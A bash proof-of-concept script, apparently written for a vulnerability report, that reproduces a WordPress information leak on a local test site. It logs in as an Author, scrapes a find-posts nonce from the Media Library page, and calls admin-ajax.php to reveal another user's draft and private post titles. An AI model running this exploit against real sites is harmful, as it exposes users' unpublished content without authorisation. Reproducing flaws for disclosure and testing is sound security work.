#!/usr/bin/env bash
# Real HTTP reproduction: Author obtains the nonce from upload.php and reads
# another user's draft/private post metadata through admin-ajax.php?action=find-posts.
set -Eeuo pipefail

BASE_URL="http://localhost:${LOCAL_PORT:-8889}"
SUFFIX="${GITHUB_RUN_ID:-$$}"
AUTHOR_LOGIN="wp_findposts_author_${SUFFIX}"
EDITOR_LOGIN="wp_findposts_editor_${SUFFIX}"
AUTHOR_PASSWORD="AuthorPass-${SUFFIX}-OnlyTest"
EDITOR_PASSWORD="EditorPass-${SUFFIX}-OnlyTest"
AUTHOR_EMAIL="${AUTHOR_LOGIN}@example.org"
EDITOR_EMAIL="${EDITOR_LOGIN}@example.org"
DRAFT_TITLE="WP-FINDPOSTS-PRIVATE-DRAFT-${SUFFIX}"
PRIVATE_TITLE="WP-FINDPOSTS-PRIVATE-POST-${SUFFIX}"
TMP_DIR="$(mktemp -d)"
COOKIE_JAR="$TMP_DIR/cookies.txt"
trap 'rm -rf "$TMP_DIR"' EXIT

wpcli() {
  npm --silent run env:cli -- "$@" --path=/var/www/src
}
fail() {
  echo "FAIL: $*" >&2
  exit 1
}
for binary in curl jq python3; do
  command -v "$binary" >/dev/null 2>&1 || fail "Missing required command: $binary"
done

echo "[1/6] Create an Author and an Editor..."
AUTHOR_ID="$(wpcli user create "$AUTHOR_LOGIN" "$AUTHOR_EMAIL" --role=author --user_pass="$AUTHOR_PASSWORD" --porcelain)"
EDITOR_ID="$(wpcli user create "$EDITOR_LOGIN" "$EDITOR_EMAIL" --role=editor --user_pass="$EDITOR_PASSWORD" --porcelain)"
[[ "$AUTHOR_ID" =~ ^[0-9]+$ && "$EDITOR_ID" =~ ^[0-9]+$ ]] || fail "Unexpected user IDs."

echo "[2/6] Create Editor-owned draft and private posts..."
DRAFT_ID="$(wpcli post create --post_type=post --post_title="$DRAFT_TITLE" --post_status=draft --post_author="$EDITOR_ID" --porcelain)"
PRIVATE_ID="$(wpcli post create --post_type=post --post_title="$PRIVATE_TITLE" --post_status=private --post_author="$EDITOR_ID" --porcelain)"
[[ "$DRAFT_ID" =~ ^[0-9]+$ && "$PRIVATE_ID" =~ ^[0-9]+$ ]] || fail "Unexpected post IDs."

CAN_UPLOAD="$(wpcli eval "wp_set_current_user($AUTHOR_ID); echo current_user_can('upload_files') ? '1' : '0';")"
CAN_READ_DRAFT="$(wpcli eval "wp_set_current_user($AUTHOR_ID); echo current_user_can('read_post', $DRAFT_ID) ? '1' : '0';")"
CAN_EDIT_DRAFT="$(wpcli eval "wp_set_current_user($AUTHOR_ID); echo current_user_can('edit_post', $DRAFT_ID) ? '1' : '0';")"
[[ "$CAN_UPLOAD" == "1" ]] || fail "Author lacks upload_files; test precondition not met."
[[ "$CAN_READ_DRAFT" == "0" && "$CAN_EDIT_DRAFT" == "0" ]] || fail "Author unexpectedly has access to Editor draft."

echo "[3/6] Log in as Author and obtain the nonce from the Media Library..."
curl -sS -o "$TMP_DIR/login-form.html" -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/wp-login.php"
LOGIN_CODE="$(curl -sS -L -o "$TMP_DIR/login.html" -w '%{http_code}' -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
  --data-urlencode "log=$AUTHOR_LOGIN" \
  --data-urlencode "pwd=$AUTHOR_PASSWORD" \
  --data-urlencode 'wp-submit=Log In' \
  --data-urlencode "redirect_to=$BASE_URL/wp-admin/" \
  --data-urlencode 'testcookie=1' \
  "$BASE_URL/wp-login.php")"
[[ "$LOGIN_CODE" == "200" ]] || fail "Author login failed with HTTP $LOGIN_CODE."
grep -q 'wordpress_logged_in_' "$COOKIE_JAR" || fail "Author login cookie was not set."

UPLOAD_CODE="$(curl -sS -o "$TMP_DIR/upload.html" -w '%{http_code}' -b "$COOKIE_JAR" "$BASE_URL/wp-admin/upload.php?mode=list")"
[[ "$UPLOAD_CODE" == "200" ]] || fail "Author could not open Media Library list view (HTTP $UPLOAD_CODE)."
FIND_NONCE="$(python3 - "$TMP_DIR/upload.html" <<'PY'
from html.parser import HTMLParser
import sys
class Inputs(HTMLParser):
    def __init__(self):
        super().__init__()
        self.values = []
    def handle_starttag(self, tag, attrs):
        if tag == 'input':
            item = dict(attrs)
            if item.get('name') == '_ajax_nonce' and item.get('value'):
                self.values.append(item['value'])
p = Inputs()
with open(sys.argv[1], encoding='utf-8', errors='replace') as f:
    p.feed(f.read())
if not p.values:
    raise SystemExit('find-posts nonce not found in upload.php HTML')
print(p.values[0])
PY
)" || fail "Could not extract find-posts nonce."
[[ -n "$FIND_NONCE" ]] || fail "Empty find-posts nonce."

echo "[4/6] Call find-posts as Author..."
AJAX_CODE="$(curl -sS -o "$TMP_DIR/find-posts.json" -w '%{http_code}' -b "$COOKIE_JAR" \
  --data-urlencode 'action=find-posts' \
  --data-urlencode "_ajax_nonce=$FIND_NONCE" \
  --data-urlencode "ps=WP-FINDPOSTS-PRIVATE-${SUFFIX}" \
  "$BASE_URL/wp-admin/admin-ajax.php")"
[[ "$AJAX_CODE" == "200" ]] || { cat "$TMP_DIR/find-posts.json"; fail "find-posts returned HTTP $AJAX_CODE."; }
jq -e '.success == true' "$TMP_DIR/find-posts.json" >/dev/null || { cat "$TMP_DIR/find-posts.json"; fail "AJAX response was not successful."; }
jq -r '.data' "$TMP_DIR/find-posts.json" > "$TMP_DIR/find-posts.html"
grep -Fq "found-$DRAFT_ID" "$TMP_DIR/find-posts.html" || fail "Draft ID was not disclosed."
grep -Fq "$DRAFT_TITLE" "$TMP_DIR/find-posts.html" || fail "Draft title was not disclosed."
grep -Fq "found-$PRIVATE_ID" "$TMP_DIR/find-posts.html" || fail "Private post ID was not disclosed."
grep -Fq "$PRIVATE_TITLE" "$TMP_DIR/find-posts.html" || fail "Private post title was not disclosed."

echo "[5/6] Confirm Author still lacks read access through Core capability checks..."
[[ "$CAN_READ_DRAFT" == "0" && "$CAN_EDIT_DRAFT" == "0" ]] || fail "Unexpected capability results."

echo "[6/6] Confirmed: media-library AJAX reveals other users' non-public post metadata."
cat <<EOF
RESULT=WP_AJAX_FIND_POSTS_NONPUBLIC_POST_DISCLOSURE_CONFIRMED
wordpress_branch=7.2
php=8.4
mariadb=11.8
author_user_id=$AUTHOR_ID
editor_user_id=$EDITOR_ID
draft_post_id=$DRAFT_ID
private_post_id=$PRIVATE_ID
author_can_upload_files=$CAN_UPLOAD
author_can_read_editor_draft=$CAN_READ_DRAFT
author_can_edit_editor_draft=$CAN_EDIT_DRAFT
upload_page_http=$UPLOAD_CODE
find_posts_ajax_http=$AJAX_CODE
draft_title_returned=yes
private_post_title_returned=yes
EOF
